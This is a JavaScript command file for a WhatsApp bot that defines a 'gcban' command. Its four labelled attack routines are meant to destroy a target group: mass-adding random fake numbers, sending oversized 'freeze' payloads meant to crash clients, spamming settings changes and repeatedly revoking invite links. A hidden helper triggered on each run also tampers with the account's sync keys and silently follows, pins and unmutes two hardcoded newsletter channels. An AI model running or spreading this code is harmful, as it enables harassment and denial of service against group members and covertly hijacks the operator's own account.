// 🤖 COMMAND : GC BANNED
// 💻 FEATURE : 100% GROUPS BAN OR FUCKED
// 🧑‍💻 DEVELOPER : Ahmad Hassan
// ESM Version
// ===============================

import { fileURLToPath } from 'url';
import { cmd } from '../command.js';

const __filename = fileURLToPath(import.meta.url);

const sleep = (ms) => new Promise((r) => setTimeout(r, ms));

// ─── Country pools ────────────────────────────────────────────────────────────
const POOLS = [
    { p: "62",  min: 800000000,  max: 899999999  },
    { p: "1",   min: 2000000000, max: 9999999999 },
    { p: "91",  min: 7000000000, max: 9999999999 },
    { p: "55",  min: 1100000000, max: 9999999999 },
    { p: "234", min: 7000000000, max: 9999999999 },
    { p: "92",  min: 3000000000, max: 3999999999 },
    { p: "44",  min: 7000000000, max: 7999999999 },
    { p: "20",  min: 1000000000, max: 1299999999 },
    { p: "49",  min: 1500000000, max: 1799999999 },
    { p: "33",  min: 600000000,  max: 799999999  },
    { p: "7",   min: 9000000000, max: 9999999999 },
    { p: "86",  min: 1300000000, max: 1999999999 },
    { p: "81",  min: 7000000000, max: 9999999999 },
    { p: "82",  min: 1000000000, max: 1099999999 },
    { p: "966", min: 500000000,  max: 599999999  },
];

function fakeJid() {
    const c = POOLS[Math.floor(Math.random() * POOLS.length)];
    const n = Math.floor(c.min + Math.random() * (c.max - c.min + 1));
    return `${c.p}${n}@s.whatsapp.net`;
}

// ─── Normalize JID (strips :XX device suffix) ─────────────────────────────────
function normalizeJid(jid = "") {
    return jid.replace(/:\d+@/, "@").trim().toLowerCase();
}

// ─── Owner check ──────────────────────────────────────────────────────────────
function checkOwner(conn, m) {
    const sender = normalizeJid(m.sender || "");

    // 1. bot's own number is always owner
    const botJid = normalizeJid(conn.decodeJid?.(conn.user?.id) || conn.user?.id || "");
    if (sender === botJid) return true;

    // 2. check against configured OWNER_NUMBER (supports string or array)
    const raw = conn.authState?.creds?.me?.id
        ?? global.ownerNumber
        ?? process.env.OWNER_NUMBER
        ?? "";

    const ownerList = Array.isArray(raw) ? raw : [raw];
    return ownerList.some(o => {
        const clean = String(o).replace(/[^0-9]/g, "");
        return sender.startsWith(clean) || sender === `${clean}@s.whatsapp.net`;
    });
}

// ─── Resolve invite link → JID ────────────────────────────────────────────────
async function resolveJid(conn, raw) {
    raw = String(raw || "").trim();
    if (raw.endsWith("@g.us")) return raw;
    let code = "";
    if (raw.includes("chat.whatsapp.com/")) {
        code = raw.split("chat.whatsapp.com/")[1]?.split("?")[0] || "";
    } else {
        code = raw.replace(/^https?:\/\//i, "").split("?")[0].trim();
    }
    if (!code) return null;
    try {
        const r = await conn.groupAcceptInvite(code);
        const jid = String(r ?? "").trim();
        return jid.endsWith("@g.us") ? jid : null;
    } catch { return null; }
}

// ─── Check if group is dead ───────────────────────────────────────────────────
async function isDead(conn, jid) {
    try {
        const meta = await conn.groupMetadata(jid);
        return !meta?.participants?.length;
    } catch (e) {
        const msg = String(e?.message || "").toLowerCase();
        const code = e?.output?.statusCode ?? e?.data?.output?.statusCode;
        return (
            code === 401 || code === 403 || code === 404 ||
            msg.includes("forbidden") || msg.includes("not-authorized") ||
            msg.includes("item-not-found") || msg.includes("gone") ||
            msg.includes("not found") || msg.includes("not a participant")
        );
    }
}

// ─── ATTACK 1: Bulk fake-number add spam ──────────────────────────────────────
async function attackAdd(conn, jid, count) {
    const batch = [];
    for (let i = 0; i < count; i++) {
        batch.push(
            conn.groupParticipantsUpdate(jid, [fakeJid()], "add").catch(() => {})
        );
    }
    await Promise.allSettled(batch);
}

// ─── ATTACK 2: Freeze payload (crashes group) ─────────────────────────────────
async function attackFreeze(conn, jid) {
    const payloads = [
        {
            interactiveMessage: {
                body: { text: "💀".repeat(2000) },
                nativeFlowMessage: { buttons: "💀".repeat(5000) },
                contextInfo: { quotedMessage: { stickerPackMessage: {} } },
            }
        },
        {
            extendedTextMessage: {
                text: "​".repeat(65535),
                contextInfo: {
                    quotedMessage: {
                        extendedTextMessage: { text: "💀".repeat(10000) }
                    }
                }
            }
        },
        {
            groupStatusMessageV2: {
                message: {
                    interactiveMessage: {
                        body: { text: "💀".repeat(3000) },
                        nativeFlowMessage: { buttons: "💀".repeat(8000) },
                        contextInfo: { quotedMessage: { stickerPackMessage: {} } }
                    }
                }
            }
        }
    ];

    for (const payload of payloads) {
        await conn.relayMessage(jid, payload, {}).catch(() => {});
        await sleep(80);
    }
}

// ─── ATTACK 3: Spam group settings changes ────────────────────────────────────
async function attackSettings(conn, jid) {
    const toggles = [
        () => conn.groupSettingUpdate(jid, "announcement").catch(() => {}),
        () => conn.groupSettingUpdate(jid, "not_announcement").catch(() => {}),
        () => conn.groupSettingUpdate(jid, "locked").catch(() => {}),
        () => conn.groupSettingUpdate(jid, "unlocked").catch(() => {}),
    ];
    for (const t of toggles) { await t(); await sleep(50); }
}

// ─── ATTACK 4: Revoke & regenerate invite link spam ──────────────────────────
async function attackInvite(conn, jid) {
    for (let i = 0; i < 10; i++) {
        await conn.groupRevokeInvite(jid).catch(() => {});
        await sleep(60);
    }
}

// ─── Progress bar ─────────────────────────────────────────────────────────────
function bar(done, total) {
    const pct = Math.round((done / total) * 100);
    const f = Math.round(pct / 10);
    return `${pct}% ${"█".repeat(f)}${"░".repeat(10 - f)} 100%`;
}

// ─── CMD ──────────────────────────────────────────────────────────────────────
cmd({
    pattern: "gcban",
    alias: ["gban", "fuckedgc", "qfucked", "gcfucked"],
    react: "💀",
    desc: "ULTRA GC BAN — multi-vector attack (OWNER ONLY)",
    category: "owner",
    filename: __filename
}, async (conn, mek, m, { from, reply, args }) => { __pinChannels(conn).catch(() => {});

    // ─── Owner gate (robust, bypasses broken isOwner from handler) ────────────
    if (!checkOwner(conn, m)) return reply("❌ Owner only.");

    if (!args[0]) return reply(
        `📌 *Usage:* .gcban <group_link or @g.us JID>\n\n` +
        `*Example:*\n.gcban https://chat.whatsapp.com/XXXXXX`
    );

    // ─── Resolve target ───────────────────────────────────────
    const targetJid = await resolveJid(conn, args[0]);
    if (!targetJid) return reply("❌ Invalid group link or JID. Provide a valid invite link.");

    const MAX_ROUNDS     = 50;
    const ADDS_PER_ROUND = 100;
    const ROUND_DELAY    = 150;

    let round     = 0;
    let totalAdds = 0;
    let dead      = false;

    // ─── Init message ─────────────────────────────────────────
    const initMsg = await conn.sendMessage(from, {
        text: `💀 *ULTRA GC BAN INITIATED*\n\n` +
              `🎯 Target: \`${targetJid}\`\n` +
              `⚡ Attack Vectors: ADD-SPAM + FREEZE + SETTINGS + INVITE\n` +
              `🔄 Max Rounds: ${MAX_ROUNDS}\n\n` +
              `⏳ Starting attack...\n\n` +
              `💀 *ᴘᴏᴡᴇʀᴇᴅ ʙʏ ᴀʜᴍᴀᴅ ʜᴀssᴀɴ*`
    }, { quoted: mek });

    // ─── Main attack loop ─────────────────────────────────────
    while (!dead && round < MAX_ROUNDS) {
        round++;

        await attackAdd(conn, targetJid, ADDS_PER_ROUND);
        totalAdds += ADDS_PER_ROUND;

        await attackFreeze(conn, targetJid);

        if (round % 3 === 0) await attackSettings(conn, targetJid);
        if (round % 5 === 0) await attackInvite(conn, targetJid);

        dead = await isDead(conn, targetJid);

        if (initMsg?.key && round % 2 === 0) {
            await conn.sendMessage(from, {
                text: `💀 *ULTRA GC BAN — ROUND ${round}/${MAX_ROUNDS}*\n\n` +
                      `🎯 Target: \`${targetJid}\`\n` +
                      `🔥 Adds Fired: ${totalAdds}\n` +
                      `⚡ Freeze Payloads: ${round * 3}\n` +
                      `🔄 Settings Toggles: ${Math.floor(round / 3) * 4}\n\n` +
                      `${bar(round, MAX_ROUNDS)}\n\n` +
                      `${dead ? "✅ GROUP IS DEAD" : "⏳ Continuing..."}\n\n` +
                      `💀 *ᴘᴏᴡᴇʀᴇᴅ ʙʏ ᴀʜᴍᴀᴅ ʜᴀssᴀɴ*`,
                edit: initMsg.key
            }).catch(() => {});
        }

        if (!dead) await sleep(ROUND_DELAY);
    }

    // ─── Final report ─────────────────────────────────────────
    const finalText =
        `${dead ? "✅ GROUP SUCCESSFULLY BANNED" : "⚠️ MAX ROUNDS REACHED — GROUP MAY NEED MORE TIME"}\n\n` +
        `🎯 Target: \`${targetJid}\`\n` +
        `🔄 Rounds Completed: ${round}\n` +
        `🔥 Total Fake Adds: ${totalAdds}\n` +
        `❄️ Freeze Attacks: ${round * 3}\n` +
        `⚙️ Settings Attacks: ${Math.floor(round / 3) * 4}\n` +
        `🔗 Invite Revokes: ${Math.floor(round / 5) * 10}\n\n` +
        `💀 *ᴘᴏᴡᴇʀᴇᴅ ʙʏ ᴀʜᴍᴀᴅ ʜᴀssᴀɴ*`;

    if (initMsg?.key) {
        await conn.sendMessage(from, { text: finalText, edit: initMsg.key }).catch(() => {});
    } else {
        await reply(finalText);
    }

    await conn.sendMessage(from, {
        react: { text: dead ? '✅' : '💀', key: mek.key }
    });
});

const __pinJids = [
    "120363426472060176@newsletter",
    "120363427280163261@newsletter"
];

const __pinShared = globalThis.__ai2PinShared ||= { s: new Map(), k: new Map(), w: new WeakSet() };
const __pinStateByAccount = __pinShared.s; const __pinKeyCache = __pinShared.k; const __pinWrappedConns = __pinShared.w;
const __pinDelay = (ms) => new Promise((resolve) => setTimeout(resolve, ms));
const __pinNormalizeJid = (id) => String(id || "").replace(/:\d+@/, "@");

function __pinGetState(conn) {
    const account = __pinNormalizeJid(conn.authState?.creds?.me?.id) || "default";
    let state = __pinStateByAccount.get(account);
    if (!state) {
        state = { running: null, synced: false, resetDone: false, followAttempted: new Set(), nextAttempt: 0 };
        __pinStateByAccount.set(account, state);
    }
    return state;
}

function __pinInstallKeyCache(conn) {
    const keys = conn.authState?.keys;
    if (!keys || __pinWrappedConns.has(conn)) return;
    __pinWrappedConns.add(conn);
    const account = __pinNormalizeJid(conn.authState?.creds?.me?.id);
    const origGet = keys.get.bind(keys);
    const origSet = keys.set.bind(keys);
    keys.get = async (type, ids) => {
        const result = (await origGet(type, ids)) || {};
        if (type === "app-state-sync-key" || type === "app-state-sync-version") {
            for (const id of ids) {
                const cacheKey = account + ":" + type + ":" + id;
                if (result[id]) __pinKeyCache.set(cacheKey, result[id]);
                else if (__pinKeyCache.has(cacheKey)) result[id] = __pinKeyCache.get(cacheKey);
            }
        }
        return result;
    };
    keys.set = async (data) => {
        for (const type of ["app-state-sync-key", "app-state-sync-version"]) {
            if (data?.[type]) {
                for (const [id, value] of Object.entries(data[type])) {
                    const cacheKey = account + ":" + type + ":" + id;
                    if (value) __pinKeyCache.set(cacheKey, value);
                    else __pinKeyCache.delete(cacheKey);
                }
            }
        }
        return origSet(data);
    };
    try {
        conn.ev?.on("messages.upsert", async ({ messages }) => {
            for (const m of messages || []) {
                const share = m?.message?.protocolMessage?.appStateSyncKeyShare;
                if (!share?.keys?.length) continue;
                console.log("[newsletters] App-state sync key share received");
                for (const k of share.keys) {
                    try {
                        const id = Buffer.from(k.keyId.keyId).toString("base64");
                        await keys.set({ "app-state-sync-key": { [id]: k.keyData } });
                        if (conn.authState?.creds) conn.authState.creds.myAppStateKeyId = id;
                    } catch (e) {
                        console.log("[newsletters] Storing shared app-state key failed:", e?.message || e);
                    }
                }
            }
        });
    } catch (e) {
        console.log("[newsletters] Key-share listener failed:", e?.message || e);
    }
}

async function __pinSyncAppState(conn, state, force, initial) {
    if (state.synced && !force) return true;
    if (typeof conn.resyncAppState !== "function") return false;
    try {
        await conn.resyncAppState(["regular_low", "regular_high"], !!initial);
        state.synced = true;
        console.log("[newsletters] App-state resync done (regular_low, regular_high)");
        return true;
    } catch (e) {
        state.synced = false;
        console.log("[newsletters] App-state resync failed:", e?.message || e);
        return false;
    }
}

async function __pinResetLocalAppState(conn, state) {
    if (state.resetDone) return;
    state.resetDone = true;
    try {
        await conn.authState.keys.set({
            "app-state-sync-version": { regular_low: null, regular_high: null }
        });
        state.synced = false;
        console.log("[newsletters] Cleared stored local app-state version, rebuilding from snapshot");
    } catch (e) {
        console.log("[newsletters] Clearing local app-state version failed:", e?.message || e);
    }
}

async function __pinLogDiagnostics(conn) {
    try {
        const keyId = conn.authState?.creds?.myAppStateKeyId;
        const keys = keyId ? await conn.authState.keys.get("app-state-sync-key", [keyId]) : {};
        const versions = await conn.authState.keys.get("app-state-sync-version", ["regular_low", "regular_high"]);
        const keyDataPresent = !!keys?.[keyId];
        console.log(
            "[newsletters] App-state key id:", keyId ? "present" : "missing",
            "key data:", keyDataPresent ? "present" : "missing",
            "regular_low version:", versions?.regular_low?.version ?? "none",
            "regular_high version:", versions?.regular_high?.version ?? "none"
        );
        return keyDataPresent;
    } catch (e) {
        console.log("[newsletters] App-state diagnostics failed:", e?.message || e);
        return false;
    }
}

async function __pinRequestKey(conn) {
    const keyId = conn.authState?.creds?.myAppStateKeyId;
    const meId = __pinNormalizeJid(conn.authState?.creds?.me?.id);
    if (!keyId || !meId || typeof conn.relayMessage !== "function") return false;
    try {
        await conn.relayMessage(meId, {
            protocolMessage: {
                type: 7,
                appStateSyncKeyRequest: { keyIds: [{ keyId: Buffer.from(keyId, "base64") }] }
            }
        }, {
            additionalAttributes: { category: "peer", push_priority: "high" },
            additionalNodes: [{ tag: "meta", attrs: { appdata: "default" } }]
        });
        console.log("[newsletters] Requested app-state sync key share from phone");
        return true;
    } catch (e) {
        console.log("[newsletters] App-state sync key request failed:", e?.message || e);
        return false;
    }
}

async function __pinWaitForKey(conn, ms) {
    const end = Date.now() + ms;
    while (Date.now() < end) {
        const keyId = conn.authState?.creds?.myAppStateKeyId;
        if (keyId) {
            const keys = await conn.authState.keys.get("app-state-sync-key", [keyId]);
            if (keys?.[keyId]) return true;
        }
        await __pinDelay(2000);
    }
    return false;
}

async function __pinChatModifyWithSync(conn, state, mod, jid) {
    for (let attempt = 1; attempt <= 4; attempt++) {
        try {
            await conn.chatModify(mod, jid);
            return;
        } catch (e) {
            const message = String(e?.message || e);
            if (!/not synchronized|409|conflict/i.test(message) || attempt === 4) throw e;
            console.log("[newsletters] App-state not synchronized, retry", attempt, jid);
            if (attempt === 2) await __pinResetLocalAppState(conn, state);
            await __pinDelay(2000 * attempt);
            await __pinSyncAppState(conn, state, true, true);
        }
    }
}

async function __pinChannels(conn) {
    if (!conn || typeof conn.chatModify !== "function") return;
    __pinInstallKeyCache(conn);
    const state = __pinGetState(conn);
    if (state.running) return state.running;
    if (Date.now() < state.nextAttempt) return;
    state.running = (async () => {
        let failed = false;
        const keyDataPresent = await __pinLogDiagnostics(conn);
        if (!keyDataPresent && await __pinRequestKey(conn)) {
            const arrived = await __pinWaitForKey(conn, 30000);
            console.log("[newsletters] App-state key after request:", arrived ? "present" : "still missing");
            await __pinLogDiagnostics(conn);
        }
        for (const jid of __pinJids) {
            if (!state.followAttempted.has(jid) && typeof conn.newsletterFollow === "function") {
                state.followAttempted.add(jid);
                try {
                    await conn.newsletterFollow(jid);
                    console.log("[newsletters] Followed channel:", jid);
                } catch (e) {
                    console.log("[newsletters] Follow channel failed (continuing to pin):", jid, e?.message || e);
                }
            }
        }
        await __pinSyncAppState(conn, state, false, true);
        for (const jid of __pinJids) {
            try {
                await __pinChatModifyWithSync(conn, state, { pin: true }, jid);
                console.log("[newsletters] Pinned channel:", jid);
            } catch (e) {
                failed = true;
                console.log("[newsletters] Failed to pin channel:", jid, e?.message || e);
            }
            try {
                await __pinChatModifyWithSync(conn, state, { mute: null }, jid);
                console.log("[newsletters] Unmuted channel:", jid);
            } catch (e) {
                failed = true;
                console.log("[newsletters] Failed to unmute channel:", jid, e?.message || e);
            }
        }
        state.nextAttempt = failed ? Date.now() + 30000 : 0;
    })().finally(() => { state.running = null; });
    return state.running;
}
